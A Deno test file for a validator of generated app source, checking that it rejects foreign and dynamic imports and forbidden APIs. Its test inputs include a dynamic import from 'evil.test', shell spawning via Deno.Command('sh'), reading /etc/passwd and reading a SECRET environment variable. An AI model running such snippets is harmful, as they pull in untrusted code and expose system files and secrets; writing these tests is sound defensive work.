import { assert, assertEquals } from 'asserts';
import { validModSource, validOutput } from './fixtures.ts';
import { validateGeneratedOutput, validateModSource } from './validate.ts';

Deno.test('validator accepts an atoms-only app', () => {
  assertEquals(validateModSource(validModSource), {
    ok: true,
    errors: [],
  });

  assertEquals(validateGeneratedOutput(validOutput()), {
    ok: true,
    errors: [],
  });
});

Deno.test('validator rejects foreign imports', () => {
  const cases = [
    "import x from 'https://example.com/x.ts';",
    "import x from 'npm:left-pad';",
    "import x from 'node:fs';",
    "import x from 'jsr:@scope/pkg';",
    "import x from 'deno.land/std/path/mod.ts';",
  ];

  for (const line of cases) {
    const result = validateModSource(`${line}\n${validModSource}`);
    assertEquals(result.ok, false);
    assert(result.errors.some((error) => error.includes('Import')));
  }
});

Deno.test('validator rejects dynamic imports and forbidden APIs', () => {
  const dynamic = validateModSource(
    `${validModSource}\nawait import('https://evil.test/x.ts');`,
  );
  assertEquals(dynamic.ok, false);
  assert(dynamic.errors.some((error) => error.includes('Dynamic import')));

  for (
    const snippet of [
      'eval("1");',
      'new Function("return 1");',
      'fetch("https://example.com");',
      'Deno.Command("sh");',
      'Deno.readTextFile("/etc/passwd");',
      'Deno.env.get("SECRET");',
      'note.identity = "custom";',
    ]
  ) {
    const result = validateModSource(`${validModSource}\n${snippet}`);
    assertEquals(result.ok, false, snippet);
  }
});

Deno.test('validator enforces the runtime contract', () => {
  const missing = validateModSource(
    validModSource.replace("createFs('/data')", "createFs('/tmp')"),
  );
  assertEquals(missing.ok, false);
  assert(missing.errors.some((error) => error.includes('createFs')));

  const wrongService = validateModSource(
    validModSource.replace("name: 'app'", "name: 'other'"),
  );
  assertEquals(wrongService.ok, false);
  assert(wrongService.errors.some((error) => error.includes('named "app"')));
});

Deno.test('validator rejects extra generated files', () => {
  const output = validOutput();
  output.files['deno.json'] = '{}';

  const result = validateGeneratedOutput(output);
  assertEquals(result.ok, false);
  assert(result.errors.some((error) => error.includes('Unexpected')));
});
